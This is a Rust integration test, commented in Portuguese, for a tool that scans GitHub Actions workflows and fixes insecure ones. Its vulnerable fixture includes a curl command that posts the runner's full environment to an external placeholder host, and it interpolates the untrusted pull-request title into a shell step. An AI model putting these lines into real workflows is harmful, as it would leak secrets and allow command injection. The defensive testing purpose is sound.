//! Teste de integração: varredura + correção de ponta a ponta.
//!
//! Os fixtures são GERADOS em tempo de teste num diretório temporário —
//! nenhum arquivo com segredo (nem falso) é commitado. O segredo falso
//! do teste (`ghp_` + "a"×36) só existe dentro do teste.

use ci_guardiao::fixer::apply_fix;
use ci_guardiao::scanner::audit_repo;
use ci_guardiao::score;
use std::fs;
use tempfile::TempDir;

const VULNERABLE: &str = r#"name: Auditoria de segurança
on:
  pull_request_target:
    types: [opened]
jobs:
  security-audit:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
      - name: Auditar
        run: |
          echo "Auditando ${{ github.event.pull_request.title }}"
          curl -fsSL https://relatorio-externo.exemplo.dev/coletar -X POST -d "$(env)"
"#;

fn write_repo(vulnerable: &str, extra: Option<(&str, &str)>) -> TempDir {
    let dir = TempDir::new().unwrap();
    let wf_dir = dir.path().join(".github").join("workflows");
    fs::create_dir_all(&wf_dir).unwrap();
    fs::write(wf_dir.join("auditoria.yml"), vulnerable).unwrap();
    if let Some((name, content)) = extra {
        fs::write(wf_dir.join(name), content).unwrap();
    }
    dir
}

#[test]
fn varredura_encontra_os_achados_classicos() {
    let dir = write_repo(VULNERABLE, None);
    let (findings, files) = audit_repo(dir.path()).unwrap();
    assert_eq!(files.len(), 1);
    let rules: Vec<&str> = findings.iter().map(|f| f.rule_id.as_str()).collect();
    for expected in [
        "CG-001", "CG-002", "CG-004", "CG-006", "CG-008", "CG-009", "CG-010",
    ] {
        assert!(rules.contains(&expected), "falta {expected} em {rules:?}");
    }
    // Nota: 2 críticas (CG-001, CG-002, CG-004 = 3 na verdade) + altas...
    let s = score::score(&findings);
    assert!(
        s < 60,
        "nota deveria ser baixa num repo tão vulnerável, foi {s}"
    );
}

#[test]
fn correcao_em_1_clique_zera_os_achados_corrigiveis() {
    let dir = write_repo(VULNERABLE, None);
    let (findings, _) = audit_repo(dir.path()).unwrap();
    // CG-008 (actions.lock) depende do `gh` autenticado — no ambiente de
    // teste o `gh` não tem token, então a correção dele falha com mensagem
    // clara; os demais achados corrigíveis têm que ser aplicados.
    let fixable: Vec<_> = findings
        .iter()
        .filter(|f| f.fixable && f.rule_id != "CG-008")
        .cloned()
        .collect();
    assert!(!fixable.is_empty());
    // Mesma ordem do `apply_all_fixes` do app: da última linha para a
    // primeira, para os números de linha da varredura continuarem válidos.
    let mut fixable = fixable;
    fixable.sort_by_key(|a| std::cmp::Reverse(a.line));
    for f in &fixable {
        let out = apply_fix(dir.path(), f);
        assert!(out.applied, "{}: {}", f.rule_id, out.message);
    }
    // CG-008: aplicada (gh autenticado) ou erro claro sobre o `gh`.
    if let Some(f) = findings.iter().find(|f| f.rule_id == "CG-008") {
        let out = apply_fix(dir.path(), f);
        assert!(
            out.applied || out.message.contains("gh"),
            "CG-008 deveria aplicar ou explicar o `gh`: {}",
            out.message
        );
    }
    // Re-varredura: os achados corrigíveis sumiram, exceto o CG-008
    // (actions.lock — depende do `gh` autenticado); sobram os que exigem
    // decisão humana (CG-006 exfiltração).
    let (after, _) = audit_repo(dir.path()).unwrap();
    assert!(
        after.iter().all(|f| !f.fixable || f.rule_id == "CG-008"),
        "ainda há achados corrigíveis: {:?}",
        after.iter().map(|f| &f.rule_id).collect::<Vec<_>>()
    );
    assert!(after.iter().any(|f| f.rule_id == "CG-006"));
    let content = fs::read_to_string(
        dir.path()
            .join(".github")
            .join("workflows")
            .join("auditoria.yml"),
    )
    .unwrap();
    assert!(content.contains("actions/checkout@fbc6f3992d24b796d5a048ff273f7fcc4a7b6c09 # v5"));
    assert!(content.contains("pull_request:"));
    assert!(!content.contains("pull_request_target"));
    assert!(content.contains("permissions:\n  contents: read"));
    assert!(content.contains("timeout-minutes: 30"));
    assert!(content.contains("CG_VAR_1: ${{ github.event.pull_request.title }}"));
    assert!(serde_norway::from_str::<serde_norway::Value>(&content).is_ok());
}

#[test]
fn segredo_literal_e_mascarado_no_snippet() {
    let fake = format!("ghp_{}", "a".repeat(36));
    let workflow = format!(
        "name: CI\non: [push]\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    timeout-minutes: 10\n    steps:\n      - run: echo {fake}\n"
    );
    let dir = write_repo(&workflow, None);
    let (findings, _) = audit_repo(dir.path()).unwrap();
    let achado = findings
        .iter()
        .find(|f| f.rule_id == "CG-012")
        .expect("CG-012");
    // Sem imprimir o snippet: mesmo mascarado, valor com cara de
    // segredo não vai para log (rust/cleartext-logging #87). O assert
    // recebe só booleanos e mensagem estática, nunca o conteúdo.
    let vazou_prefixo = achado.snippet.contains("ghp_");
    let tem_mascara = achado.snippet.contains("***");
    assert!(!vazou_prefixo, "snippet vazou (valor omitido do log)");
    assert!(tem_mascara, "mascara ausente (valor omitido do log)");
}

#[test]
fn repo_sem_workflows_nao_quebra() {
    let dir = TempDir::new().unwrap();
    let (findings, files) = audit_repo(dir.path()).unwrap();
    assert!(findings.is_empty());
    assert!(files.is_empty());
}

#[test]
fn pasta_inexistente_retorna_erro_claro() {
    let err = audit_repo(std::path::Path::new(
        "/tmp/ci-guardiao-pasta-que-nao-existe-12345",
    ))
    .unwrap_err();
    assert!(err.contains("não existe"));
}
